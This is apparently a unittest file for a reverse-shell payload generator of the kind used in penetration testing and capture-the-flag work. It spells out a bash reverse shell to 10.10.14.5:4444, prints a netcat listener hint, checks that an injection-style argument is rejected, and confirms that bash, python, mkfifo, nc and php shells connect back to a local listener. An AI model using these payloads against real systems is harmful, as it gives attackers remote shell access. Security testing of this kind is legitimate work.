"""Run with: python3 -m unittest discover tests

The connection tests run each Linux payload against a listener on 127.0.0.1.
"""

import contextlib
import io
import shutil
import socket
import subprocess
import sys
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).parent.parent))
import shell  # noqa: E402


class ArgumentTest(unittest.TestCase):
    def run_tool(self, *args, stdin=""):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            with mock.patch("sys.stdin", io.StringIO(stdin)):
                try:
                    shell.main(list(args))
                except SystemExit as stop:
                    if isinstance(stop.code, str):
                        err.write(stop.code)
        return out.getvalue(), err.getvalue()

    def test_stdout_holds_only_the_payload(self):
        out, err = self.run_tool("10.10.14.5", "4444", "bash")
        self.assertEqual(out, "bash -c 'bash -i >& /dev/tcp/10.10.14.5/4444 0>&1'\n")
        self.assertIn("nc -lvnp 4444", err)

    def test_menu_takes_number_or_name(self):
        by_name, _ = self.run_tool("10.10.14.5", "4444", stdin="python\n")
        by_number, _ = self.run_tool("10.10.14.5", "4444", stdin="2\n")
        self.assertIn("pty.spawn", by_name)
        self.assertEqual(by_name, by_number)

    def test_bad_input_prints_no_payload(self):
        for args in (["10.10.14.999", "4444"], ["10.10.14.5", "0"], ["10.10.14.5", "70000"],
                     ["10.10.14.5", "4444x"], ["a';id;'", "4444"]):
            with self.subTest(args):
                out, err = self.run_tool(*args, "bash")
                self.assertEqual(out, "")
                self.assertTrue(err)
        self.assertEqual(self.run_tool("10.10.14.5")[0], "")
        self.assertEqual(self.run_tool("10.10.14.5", "4444", stdin="9\n")[0], "")

    def test_interface_name(self):
        self.assertIn("/127.0.0.1/", self.run_tool("lo", "4444", "bash")[0])
        with mock.patch("socket.if_nameindex", return_value=[(1, "tun0")]):
            with mock.patch("shell.interface_ip", return_value="10.10.14.7"):
                self.assertIn("/10.10.14.7/", self.run_tool("--tun0", "4444", "bash")[0])
        with mock.patch("socket.if_nameindex", return_value=[]):
            self.assertIn("VPN", self.run_tool("--tun0", "4444", "bash")[1])


class ConnectionTest(unittest.TestCase):
    def connects(self, name, binary):
        if not shutil.which(binary):
            self.skipTest(f"{binary} is not installed")
        with socket.create_server(("127.0.0.1", 0)) as server:
            server.settimeout(10)
            port = server.getsockname()[1]
            target = subprocess.Popen(
                ["sh", "-c", shell.build(name, "127.0.0.1", port)], stdin=subprocess.DEVNULL,
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True,
            )
            conn, _ = server.accept()
            with conn:
                conn.settimeout(10)
                conn.sendall(b"echo forged-$((6*7))\n")
                seen = b""
                while b"forged-42" not in seen:
                    data = conn.recv(4096)
                    self.assertTrue(data, f"connection closed after {seen!r}")
                    seen += data
                conn.sendall(b"exit\n")
            target.wait(10)

    def test_bash(self):
        self.connects("bash", "bash")

    def test_python(self):
        self.connects("python", "python3")

    def test_mkfifo(self):
        self.connects("mkfifo", "nc")

    def test_nc(self):
        if shutil.which("nc"):
            usage = subprocess.run(["nc", "-h"], capture_output=True, text=True)
            if "-e" not in (usage.stdout + usage.stderr).replace(",", " ").split():
                self.skipTest("this nc has no -e")
        self.connects("nc", "nc")

    def test_php(self):
        self.connects("php", "php")


if __name__ == "__main__":
    unittest.main()
